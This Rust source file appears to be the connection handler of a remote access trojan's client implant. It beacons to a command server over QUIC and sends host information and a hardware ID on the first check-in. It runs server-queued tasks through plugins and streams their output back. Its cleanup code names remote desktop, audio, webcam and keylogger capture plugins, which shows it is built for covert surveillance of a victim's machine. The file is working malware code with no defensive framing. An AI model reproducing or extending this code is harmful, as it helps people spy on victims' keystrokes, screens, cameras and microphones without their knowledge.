use anyhow::Result;
use std::sync::Arc;
use tokio::sync::{RwLock, mpsc};
use crate::plugins;
use crate::sys;

static IS_FIRST_BEACON: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(true);
static HWID_CACHE: std::sync::OnceLock<String> = std::sync::OnceLock::new();

pub fn reset_first_beacon() {
    IS_FIRST_BEACON.store(true, std::sync::atomic::Ordering::Relaxed);
}

#[derive(Debug, Clone)]
pub struct ConnectionResult {
    pub next_sleep_secs: Option<f64>,
    pub received_tasks: bool,
}

pub async fn handle_connection(
    connection: quinn::Connection,
    plugin_manager: Arc<RwLock<plugins::PluginManager>>,
    response_receiver: &mut mpsc::Receiver<shared::protocol::response::ClientResponse>,
    active_connection: Arc<RwLock<Option<quinn::Connection>>>,
    sleep_interval: u64,
) -> Result<ConnectionResult> {
    let _cleanup_guard = StreamingCleanupGuard {
        plugin_manager: plugin_manager.clone(),
    };
    *active_connection.write().await = Some(connection.clone());

    // 1. Authenticate & Identify
    let mut send = connection.open_uni().await?;

    let is_first = IS_FIRST_BEACON.load(std::sync::atomic::Ordering::Relaxed);
    let payload = if is_first {
        let mut info = tokio::task::spawn_blocking(sys::gather_info).await?;
        info.sleep_interval = Some(sleep_interval);
        let _ = HWID_CACHE.set(info.hwid.clone());
        IS_FIRST_BEACON.store(false, std::sync::atomic::Ordering::Relaxed);
        shared::models::client::ClientHandshake::Full(info)
    } else {
        let hwid = HWID_CACHE.get().unwrap().clone();
        let hb = tokio::task::spawn_blocking(move || sys::gather_heartbeat(hwid)).await?;
        shared::models::client::ClientHandshake::Heartbeat(hb)
    };

    let encoded_info = bincode::serialize(&payload)?;
    shared::protocol::framing::write_frame_finish(&mut send, &encoded_info).await?;
    let _ = send.stopped().await;

    let mut next_sleep = None; // Fallback
    let mut received_tasks = false;

    // 2. Receive queued tasks from server (always sent, even if empty)
    let mut recv = connection.accept_uni().await?;
    match shared::protocol::framing::read_frame_required(&mut recv).await {
        Ok(buf) => {
            if let Ok(response) =
                bincode::deserialize::<shared::models::client::ServerCheckinResponse>(&buf)
            {
                next_sleep = response.next_sleep_secs;
                received_tasks = !response.tasks.is_empty();
                tracing::debug!(
                    "Received {} queued tasks from server.",
                    response.tasks.len()
                );
                for msg in response.tasks {
                    tracing::debug!("Executing task for plugin ID: {}", msg.plugin_id);

                    let pm_lock = plugin_manager.read().await;
                    let (status, response_data, response_msg) = match pm_lock
                        .dispatch(msg.plugin_id, msg.action_id, &msg.payload)
                        .await
                    {
                        Ok(Some(data)) => (
                            shared::protocol::response::ResponseStatus::Success,
                            Some(data),
                            None,
                        ),
                        Ok(None) => (
                            shared::protocol::response::ResponseStatus::Success,
                            None,
                            None,
                        ),
                        Err(e) => (
                            shared::protocol::response::ResponseStatus::Error,
                            None,
                            Some(e.to_string()),
                        ),
                    };

                    if response_data.is_some()
                        || status == shared::protocol::response::ResponseStatus::Error
                    {
                        let response = shared::protocol::response::ClientResponse {
                            origin_plugin_id: msg.plugin_id,
                            status,
                            message: response_msg,
                            data: response_data,
                        };

                        if let Ok(mut uni_send) = connection.open_uni().await
                            && let Ok(encoded_resp) = bincode::serialize(&response)
                        {
                            let _ = shared::protocol::framing::write_frame_finish(
                                &mut uni_send,
                                &encoded_resp,
                            )
                            .await;
                            let _ = uni_send.stopped().await;
                        }
                    }
                }
            }
        }
        Err(e) => tracing::error!("Failed to read tasks stream: {}", e),
    }

    // 3. Flush any out-of-band responses from dynamic plugins
    while let Ok(response) = response_receiver.try_recv() {
        if let Ok(mut uni_send) = connection.open_uni().await
            && let Ok(encoded_resp) = bincode::serialize(&response)
        {
            let _ =
                shared::protocol::framing::write_frame_finish(&mut uni_send, &encoded_resp).await;
            let _ = uni_send.stopped().await;
        }
    }

    // 4. Streaming loop: keep connection alive while a streaming plugin (e.g. remote desktop) is active.
    //    Uses a persistent uni-stream to avoid per-frame stream open overhead.
    {
        let pm_lock = plugin_manager.read().await;
        let rd_active = pm_lock.is_streaming_active();
        drop(pm_lock);

        if rd_active {
            tracing::info!("Streaming plugin active — keeping connection alive");

            // Open a persistent uni-stream for frame data (eliminates per-frame stream open overhead)
            let mut persistent_send = connection.open_uni().await.ok();
            loop {
                tokio::select! {
                    response = response_receiver.recv() => {
                        match response {
                            Some(resp) => {
                                if let Ok(encoded_resp) = bincode::serialize(&resp) {
                                    // Try the persistent stream first
                                    let mut send_ok = false;
                                    if let Some(ref mut send) = persistent_send {
                                        match shared::protocol::framing::write_frame(send, &encoded_resp).await {
                                            Ok(()) => {
                                                send_ok = true;
                                            }
                                            Err(e) => {
                                                tracing::error!("Persistent stream write failed: {}", e);
                                                persistent_send = None;
                                            }
                                        }
                                    }
                                    // If persistent stream failed, open a fresh one
                                    if !send_ok {
                                        tracing::warn!("Falling back to new uni-stream for frame ({}B)", encoded_resp.len());
                                        if let Ok(mut uni_send) = connection.open_uni().await {
                                            let _ = shared::protocol::framing::write_frame_finish(&mut uni_send, &encoded_resp).await;
                                            let _ = uni_send.stopped().await;
                                        }
                                        // Try to reopen the persistent stream
                                        persistent_send = connection.open_uni().await.ok();
                                    }
                                }
                            }
                            None => break,
                        }
                    }
                    // Accept incoming commands from server (e.g. input events, stop)
                    incoming = connection.accept_uni() => {
                        match incoming {
                            Ok(mut recv) => {
                                let pm_clone = plugin_manager.clone();
                                tokio::spawn(async move {
                                    while let Ok(Some(buf)) = shared::protocol::framing::read_frame(&mut recv).await {
                                        if let Ok(msg) = bincode::deserialize::<shared::protocol::command::PluginMessage>(&buf) {
                                            if msg.plugin_id == 14 && msg.action_id == 122 { // ACTION_NET_BENCH_DOWNLOAD_STREAM_START
                                                let tx = {
                                                    let lock = crate::plugins::network_bench::DOWNLOAD_CHANNEL.lock().unwrap();
                                                    lock.clone()
                                                };
                                                if let Some(tx) = tx {
                                                    let mut buffer = [0u8; 65536];
                                                    while let Ok(Some(n)) = recv.read(&mut buffer).await {
                                                        if tx.send(n as u32).await.is_err() {
                                                            break;
                                                        }
                                                    }
                                                }
                                                break;
                                            }
                                            let pm_lock = pm_clone.read().await;
                                            let _ = pm_lock.dispatch(msg.plugin_id, msg.action_id, &msg.payload).await;
                                        } else if let Ok(tasks) = bincode::deserialize::<Vec<shared::protocol::command::PluginMessage>>(&buf) {
                                            let pm_lock = pm_clone.read().await;
                                            for msg in tasks {
                                                let _ = pm_lock.dispatch(msg.plugin_id, msg.action_id, &msg.payload).await;
                                            }
                                        }
                                    }
                                });
                            }
                            Err(_) => break,
                        }
                    }
                    // Check if streaming is still active every second
                    () = tokio::time::sleep(std::time::Duration::from_secs(1)) => {
                        let pm_lock = plugin_manager.read().await;
                        if !pm_lock.is_streaming_active() {
                            tracing::info!("Streaming stopped — ending connection");
                            break;
                        }
                    }
                }
            }
            // Finish the persistent stream gracefully
            if let Some(mut send) = persistent_send {
                let _ = send.finish();
                let _ = send.stopped().await;
            }
        }
    }

    Ok(ConnectionResult {
        next_sleep_secs: next_sleep,
        received_tasks,
    })
}

struct StreamingCleanupGuard {
    plugin_manager: Arc<RwLock<plugins::PluginManager>>,
}

impl Drop for StreamingCleanupGuard {
    fn drop(&mut self) {
        let pm = self.plugin_manager.clone();
        tokio::spawn(async move {
            let pm_lock = pm.read().await;
            let was_streaming = pm_lock.is_streaming_active();

            // 1. Stop remote desktop
            if let Ok(payload) = bincode::serialize(&shared::models::remotedesktop::RemoteDesktopAction::StopCapture) {
                let _ = pm_lock.dispatch(4, 0, &payload).await;
            }

            // 2. Stop audio stream
            if let Ok(payload) = bincode::serialize(&shared::models::audio::AudioAction::StopStream) {
                let _ = pm_lock.dispatch(6, 0, &payload).await;
            }

            // 3. Stop webcam
            if let Ok(payload) = bincode::serialize(&shared::models::webcam::WebcamAction::Stop) {
                let _ = pm_lock.dispatch(7, 0, &payload).await;
            }

            // 4. Stop keylogger
            if let Ok(payload) = bincode::serialize(&shared::models::keylogger::KeyloggerAction::Stop) {
                let _ = pm_lock.dispatch(16, 130, &payload).await;
            }

            if was_streaming {
                tracing::info!("Disconnected: Cleared all active streaming capture plugins.");
            }
        });
    }
}
